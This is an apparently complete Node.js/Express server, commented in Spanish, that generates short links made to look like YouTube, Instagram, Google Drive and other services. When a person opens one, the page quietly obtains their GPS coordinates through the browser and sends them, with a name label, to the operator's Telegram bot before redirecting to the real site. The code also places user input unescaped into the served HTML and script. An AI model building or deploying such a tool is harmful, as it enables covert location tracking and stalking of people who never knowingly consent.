import express from "express";
import dotenv from "dotenv";
import { v4 as uuidv4 } from "uuid";
import fetch from "node-fetch";

dotenv.config();

const app = express();
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// Almacenamiento temporal en memoria
const enlacesActivos = {};

// Destinos predefinidos
const destinos = {
  googledrive: "https://drive.google.com",
  youtube: "https://www.youtube.com",
  spotify: "https://www.spotify.com",
  instagram: "https://www.instagram.com",
  facebook: "https://www.facebook.com",
  twitter: "https://twitter.com",
  linkedin: "https://www.linkedin.com",
  pinterest: "https://www.pinterest.com",
  reddit: "https://www.reddit.com",
  tiktok: "https://www.tiktok.com"
};

// Página principal
app.get("/", (_req, res) => {
  res.send("Servidor funcionando");
});

// Test Telegram
app.get("/test-telegram", async (_req, res) => {
  try {
    const url = `https://api.telegram.org/bot${process.env.BOT_TOKEN}/sendMessage`;
    const r = await fetch(url, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: process.env.CHAT_ID,
        text: "Hola desde el servidor",
      }),
    });
    const data = await r.json();
    res.json(data);
  } catch (e) {
    console.error(e);
    res.status(500).json({ error: "Fallo enviando a Telegram" });
  }
});

// Formulario para generar enlace
app.get("/generarlink", (_req, res) => {
  let opciones = "";
  for (const key in destinos) {
    opciones += `<option value="${key}">${key}</option>`;
  }

  res.send(`
    <!doctype html>
    <html>
      <head><meta charset="utf-8"><title>Generar enlace</title></head>
      <body>
        <h1>Generar enlace para ubicación</h1>
        <form method="POST" action="/generarlink">
          <label>Nombre: <input type="text" name="name" required></label><br>
          <label>Destino predefinido:
            <select name="destino">
              ${opciones}
              <option value="">Otro personalizado</option>
            </select>
          </label><br>
          <label>Clave personalizada: <input type="text" name="clave"></label><br>
          <label>URL personalizada: <input type="url" name="url"></label><br>
          <button type="submit">Generar enlace</button>
        </form>
      </body>
    </html>
  `);
});

// Generar enlace corto y guardar datos
app.post("/generarlink", (req, res) => {
  const name = req.body.name.trim().slice(0, 64);
  let destino = req.body.destino;
  let redirectURL = "";

  if (destino && destinos[destino]) {
    redirectURL = destinos[destino]; // destino predefinido
  } else if (req.body.clave && req.body.url) {
    // destino personalizado
    destino = req.body.clave.trim();
    redirectURL = req.body.url.trim();
    destinos[destino] = redirectURL; // se agrega dinámicamente al mapa
  } else {
    destino = "googledrive";
    redirectURL = destinos[destino]; // por defecto
  }

  const id = uuidv4().slice(0, 8); // id corto
  enlacesActivos[id] = { name, redirect: redirectURL };

  const url = `${process.env.PUBLIC_URL}/${destino}/${id}`;

  res.send(`
    <p>Enlace generado:</p>
    <a href="${url}" target="_blank">${url}</a>
  `);

  // Borrar enlace automáticamente tras 10 minutos
  setTimeout(() => {
    delete enlacesActivos[id];
    console.log(`Enlace ${id} eliminado de memoria`);
  }, 10 * 60 * 1000);
});

// Ruta dinámica para capturar ubicación y redirigir
app.get("/:destino/:id", (req, res) => {
  const { destino, id } = req.params;
  const enlace = enlacesActivos[id] || {};
  const name = enlace.name || "Desconocido";
  const redirectURL = enlace.redirect || destinos[destino] || "https://drive.google.com";

  res.send(`
    <!doctype html>
    <html>
      <body>
        <script>
        console.log("Página /${destino}/:id cargada");

        const id = "${id}";
        const name = "${name}";
        const redirectURL = "${redirectURL}";

        navigator.geolocation.getCurrentPosition(
            pos => {
              console.log("Ubicación obtenida:", pos.coords);
              fetch("/api/loc/" + id, {
                method: "POST",
                headers: {"Content-Type":"application/json"},
                body: JSON.stringify({
                  lat: pos.coords.latitude,
                  lon: pos.coords.longitude,
                  accuracy: pos.coords.accuracy,
                  name: name
                })
              }).finally(() => {
                window.location.href = redirectURL;
              });
            },
            err => {
              console.error("Error geolocalización:", err);
              window.location.href = redirectURL;
            }
        );
        </script>
      </body>
    </html>
  `);
});

// Recibir ubicación y enviar a Telegram
app.post("/api/loc/:id", async (req, res) => {
  const { id } = req.params;
  const { lat, lon, accuracy, name } = req.body;
  const ts = new Date().toISOString();

  const url = `https://api.telegram.org/bot${process.env.BOT_TOKEN}/sendMessage`;
  await fetch(url, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: process.env.CHAT_ID,
      text: `Ubicación de: ${name} Latitud: ${lat} Longitud: ${lon} Precisión: ${accuracy} FechaYHora: ${ts}`,
    }),
  });

  res.sendStatus(200);
});

const PORT = process.env.PORT || 80;
app.listen(PORT, () => {
  console.log(`→ Servidor en ${process.env.PUBLIC_URL}`);
});
